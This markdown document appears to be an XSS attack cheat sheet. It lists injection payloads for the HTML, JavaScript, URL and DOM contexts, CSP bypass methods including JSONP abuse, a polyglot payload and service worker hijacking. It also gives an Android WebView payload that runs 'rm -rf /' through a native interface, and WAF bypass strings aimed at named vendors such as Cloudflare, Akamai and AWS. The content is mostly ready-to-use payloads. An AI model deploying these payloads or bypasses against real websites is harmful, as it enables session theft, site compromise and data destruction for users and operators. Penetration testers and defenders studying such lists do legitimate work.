# Vulnerabilities

### Common XSS Patterns

#### HTML Context Vulnerabilities

- Unfiltered tag injection: `<script>alert(1)</script>`
- Event handler injection: `<img src=x onerror=alert(1)>`
- SVG-based XSS: `<svg onload=alert(1)>`
- HTML5 elements: `<details ontoggle=alert(1)>`

#### JavaScript Context Vulnerabilities

- String termination: `';alert(1);//`
- Template literals: `${alert(1)}`
- JSON injection: `{"key":"value","":"";alert(1);//"}`
- Escaped quotes: `\";alert(1);//`

#### URL Context Vulnerabilities

- javascript: protocol (blocked by strict CSP): `javascript:alert(1)`
- data: URI (blocked by strict CSP): `data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==`
- vbscript: protocol (IE only, historic): `vbscript:alert(1)`

#### DOM-Based Vulnerabilities

- Location sources (window.location):
  ```
  document.location
  document.URL
  document.referrer
  window.location.href
  window.location.hash
  ```
- DOM sinks:
  ```
  document.write()
  innerHTML
  outerHTML
  insertAdjacentHTML()
  eval()
  setTimeout()/setInterval()
  ```

### Advanced XSS Techniques

#### CSP Bypass Techniques

- **Key CSP Directives**:

  ```
  script-src: Controls JavaScript sources
  default-src: Default fallback for resource loading
  child-src: Controls web workers and frames
  connect-src: Restricts URLs for fetch/XHR/WebSocket
  frame-src: Controls frame sources
  frame-ancestors: Controls page embedding
  img-src: Controls image sources
  manifest-src: Controls manifest files
  media-src: Controls media file sources
  object-src: Controls plugins
  base-uri: Controls base URL
  form-action: Controls form submissions
  ```

- **Common Bypass Methods**:
  1. **CSP Misconfiguration**:

     ```
     # Overly permissive
     default-src 'self' *;

     # Unsafe directives
     script-src 'unsafe-inline' 'unsafe-eval' data: https://www.google.com
     ```

  2. **JSONP Endpoint Abuse**:
     ```
     # If accounts.google.com is allowed
     https://accounts.google.com/o/oauth2/revoke?callback=alert(1337)
     ```
  3. **CSP Injection**: When policy is reflected from user input

     ```
     # Original policy gets modified via user input
     script-src 'self' trusted.com user_controlled_input;
     ```

  4. **Trusted Types Gaps**:
     - Policies that call `policy.createHTML(location.hash)` still sink untrusted input
     - Legacy libraries that bypass Trusted Types via `setAttribute('onclick', ...)`

- JSONP endpoints: `<script src="https://vulnerable.com/jsonp?callback=alert(1)"></script>`
- Unsafe eval: `<script src="data:;base64,YWxlcnQoMSk="></script>`
- DOM-based bypass: Using allowed sources
- Trusted Types bypass

#### Mutation XSS (mXSS)

- Parser-based injection using valid HTML that mutates when parsed
- Bypasses WAF and sanitizers through browser parsing quirks

#### Polyglot XSS

- Single payloads that work in multiple contexts:
  ```
  jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */oNcliCk=alert() )//%0D%0A%0D%0A//</stYle/</titLe/</teXtarEa/</scRipt/--!>\x3csVg/<sVg/oNloAd=alert()//>\x3e
  ```

#### Progressive Web App (PWA) XSS

- **Service Worker Hijacking**: Persistent XSS via malicious SW registration

  ```javascript
  // Inject malicious service worker
  navigator.serviceWorker.register("/evil-sw.js");
  // evil-sw.js intercepts all network requests
  ```

- **Manifest Injection**: XSS in web app manifests

  ```json
  {
    "start_url": "javascript:alert(document.cookie)",
    "name": "<img src=x onerror=alert(1)>"
  }
  ```

- **Push Notification XSS**: Payload in notification body
  ```javascript
  // If notification.body is rendered without sanitization
  registration.showNotification("Alert", {
    body: "<img src=x onerror=alert(1)>",
  });
  ```

#### Mobile WebView XSS

**Android WebView:**

```java
// setJavaScriptInterface XSS → Native code execution
webView.addJavascriptInterface(new Object() {
    @JavascriptInterface
    public void exec(String cmd) {
        Runtime.getRuntime().exec(cmd);
    }
}, "Android");
// XSS payload: <script>Android.exec('rm -rf /')</script>

// loadDataWithBaseURL universal XSS
webView.loadDataWithBaseURL("file:///android_asset/", userContent, "text/html", "UTF-8", null);
```

**iOS WKWebView:**

```swift
// evaluateJavaScript injection
webView.evaluateJavaScript("alert('\(userInput)')")

// Custom URL scheme XSS
// myapp://profile?name=<script>alert(1)</script>
```

#### WAF Bypass Techniques

```html
<!-- Cloudflare bypass (2024-2025) -->
<svg><animateTransform onbegin=alert`1`>

<!-- Akamai bypass using Unicode normalization -->
<img src=x onerror="\u0061lert(1)">

<!-- AWS WAF bypass with nested encoding -->
<iframe src="data:text/html,%3C%73%63%72%69%70%74%3E%61%6C%65%72%74%28%31%29%3C%2F%73%63%72%69%70%74%3E">

<!-- Imperva bypass using HTML entities -->
<img src=x onerror="&#x61;&#x6C;&#x65;&#x72;&#x74;(1)">

<!-- F5 BIG-IP bypass -->
<svg/onload=alert(1)//
<marquee onstart=alert(1)>

<!-- Wordfence bypass (WordPress) -->
<base href="javascript:/a/-alert(1)//">
```

#### Speculation Rules API Risks (Chrome 121+)

```html
<script type="speculationrules">
  {
    "prefetch": [
      {
        "source": "list",
        "urls": ["https://victim.com/xss?payload=<script>"]
      }
    ]
  }
</script>
<!-- Prefetch can trigger XSS in some edge cases -->
```
